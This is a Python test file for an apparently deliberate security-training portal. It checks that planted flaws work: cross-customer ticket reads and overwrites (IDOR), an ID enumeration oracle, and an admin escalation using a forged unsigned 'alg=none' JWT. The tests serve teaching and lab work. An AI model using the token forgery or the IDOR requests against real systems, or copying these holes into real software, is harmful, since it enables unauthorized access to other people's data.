"""Proves the vulnerable portal overlay allows the Kali web attacks against the
ticket REST API: Attack 4 (cross-customer read / IDOR), Attack 5 (enumeration
oracle) and Attack 6 (unauthorized overwrite / IDOR write).
Reuses the secure portal test harness; offline, starts no VM."""
import base64
import json
import os
import sys
import unittest
from pathlib import Path
from unittest.mock import patch


def _jwt(header, payload, sig=""):
    b = lambda d: base64.urlsafe_b64encode(
        json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=").decode()
    return f"{b(header)}.{b(payload)}.{sig}"

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "rag"))
from lab_flags import flag
from test_portal import Portal


class VulnPortal(Portal):
    def setUp(self):
        super().setUp()
        # Rebuild the app from the vulnerable factory against the same DB.
        from app_vuln import create_app
        with patch.dict(os.environ, PORTAL_SECRET="test", PORTAL_DATABASE=str(self.path)):
            self.app = create_app()
        self.app.testing = True
        self.client = self.app.test_client()

    def test_customers(self):
        # The inherited secure test asserts data isolation (foreign reads -> 404,
        # internal notes filtered) that this overlay deliberately removes; the
        # broken behaviour is covered by the attack tests below.
        self.skipTest("data isolation intentionally broken - see test_attack4_* / test_attack5_*")

    def test_attack4_idor_read_foreign_ticket(self):
        # Ticket 3 belongs to customer 2 (Bob); Alice (customer 1) reads it anyway
        # and gets the flag planted in its body (as lab_seed does live).
        with self.db:
            self.db.execute("UPDATE tickets SET body=body||' '||? WHERE id=3", (flag("S04"),))
        self.login("alice", "Alice-Lab-2026!")
        resp = self.client.get("/support/api/tickets/3")
        self.assertEqual(resp.status_code, 200)
        self.assertTrue(resp.json["foreign"])
        self.assertIn(flag("S04"), resp.json["body"])

    def test_attack4_own_ticket_not_foreign(self):
        # Reading your OWN ticket is allowed and not marked foreign.
        self.login("alice", "Alice-Lab-2026!")
        own = self.db.execute(
            "SELECT id FROM tickets WHERE customer_id=1 ORDER BY id LIMIT 1").fetchone()[0]
        resp = self.client.get(f"/support/api/tickets/{own}")
        self.assertEqual(resp.status_code, 200)
        self.assertFalse(resp.json["foreign"])

    def test_attack5_enumeration_oracle(self):
        # Existing id -> 200, free id -> 404: the difference enumerates the id space.
        self.login("alice", "Alice-Lab-2026!")
        self.assertEqual(self.client.get("/support/api/tickets/3").status_code, 200)
        self.assertEqual(self.client.get("/support/api/tickets/99999").status_code, 404)

    def test_attack6_cross_owner_edit_returns_flag(self):
        self.login("alice", "Alice-Lab-2026!")   # customer 1
        resp = self.post("tickets/3/edit", body="rewritten by alice")
        self.assertEqual(resp.status_code, 200)
        self.assertTrue(resp.json["foreign"])
        self.assertEqual(resp.json["flag"], flag("S06"))
        row = self.db.execute("SELECT body FROM tickets WHERE id=3").fetchone()
        self.assertEqual(row[0], "rewritten by alice")

    def _bearer(self, token):
        return self.client.get("/support/api/admin/flag",
                               headers={"Authorization": "Bearer " + token})

    def test_attack8_forged_admin_token_escalates(self):
        # A forged, unsigned (alg=none) token claiming role=admin is accepted.
        self.login("alice", "Alice-Lab-2026!")   # an ordinary customer
        forged = _jwt({"alg": "none", "typ": "JWT"}, {"sub": 0, "role": "admin"})
        resp = self._bearer(forged)
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.json["flag"], flag("S08"))

    def test_attack8_legit_customer_token_denied(self):
        # The properly-signed customer token the server issues has role=customer.
        self.login("alice", "Alice-Lab-2026!")
        token = self.post("token").json["token"]
        self.assertEqual(self._bearer(token).status_code, 403)

    def test_attack8_tampered_signature_rejected(self):
        # Keeping alg=HS256 but editing the payload breaks the signature.
        self.login("alice", "Alice-Lab-2026!")
        token = self.post("token").json["token"]
        h, _p, s = token.split(".")
        tampered = _jwt({"alg": "HS256", "typ": "JWT"}, {"sub": 0, "role": "admin"}, s)
        self.assertEqual(self._bearer(tampered).status_code, 401)


if __name__ == "__main__":
    unittest.main()
